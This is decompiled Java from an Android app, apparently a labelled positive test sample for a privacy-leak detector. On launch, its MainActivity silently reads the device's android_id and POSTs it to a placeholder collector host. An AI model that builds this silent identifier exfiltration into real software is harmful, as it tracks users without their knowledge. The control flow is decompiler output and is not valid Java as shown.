            package com.example.exp001.positive;

            import android.app.Activity;
            import android.os.Bundle;
            import android.provider.Settings;
            import java.io.IOException;
            import java.io.OutputStream;
            import java.net.HttpURLConnection;
            import java.net.URL;
            import java.nio.charset.StandardCharsets;
            
            /* JADX INFO: loaded from: classes.dex */
            public final class MainActivity extends Activity {
                private static final String TEST_ENDPOINT = "https://collector.invalid/upload";

/* 19 */        public MainActivity() {            
                }

                @Override // android.app.Activity
/* 25 */        protected void onCreate(Bundle r1) {            
/* 26 */            super.onCreate(r1);
/* 28 */            forwardToNetwork(readDeviceIdentifier());
                }

/* 31 */        private String readDeviceIdentifier() {            
/* 32 */            return Settings.Secure.getString(getContentResolver(), "android_id");
                }

/* 37 */        private void forwardToNetwork(String r1) {            
/* 38 */            transmit(r1);
                }

/* 41 */        private void transmit(String r4) {            
/* 44 */            HttpURLConnection r0 = null;
/* 45 */            HttpURLConnection r1 = (HttpURLConnection) new URL(TEST_ENDPOINT).openConnection();     // Catch: Throwable -> L11 IOException -> L15
                    goto L16
                L21:
/* 46 */            r1.setRequestMethod("POST");     // Catch: Throwable -> L7 IOException -> L9
/* 47 */            r1.setDoOutput(true);     // Catch: Throwable -> L7 IOException -> L9
/* 48 */            byte[] r42 = r4.getBytes(StandardCharsets.UTF_8);     // Catch: Throwable -> L7 IOException -> L9
/* 49 */            OutputStream r02 = r1.getOutputStream();     // Catch: Throwable -> L7 IOException -> L9
/* 50 */            r02.write(r42);     // Catch: Throwable -> L7 IOException -> L9
/* 51 */            r02.close();     // Catch: Throwable -> L7 IOException -> L9
/* 55 */            if (r1 == null) goto L23;
/* 56 */            r1.disconnect();
/* 59 */            return;
                L23:
/* 59 */            return;
                L7:
/* 55 */            th = th;
                    r0 = r1;
                L12:
                    if (r0 == null) goto L14;
/* 56 */            r0.disconnect();
                L14:
/* 58 */            throw th;
                L10:
                    r0 = r1;
                L11:
/* 55 */            th = th;
                L16:
/* 55 */            if (r0 == null) goto L25;
/* 56 */            r0.disconnect();
/* 59 */            return;
                }
            }
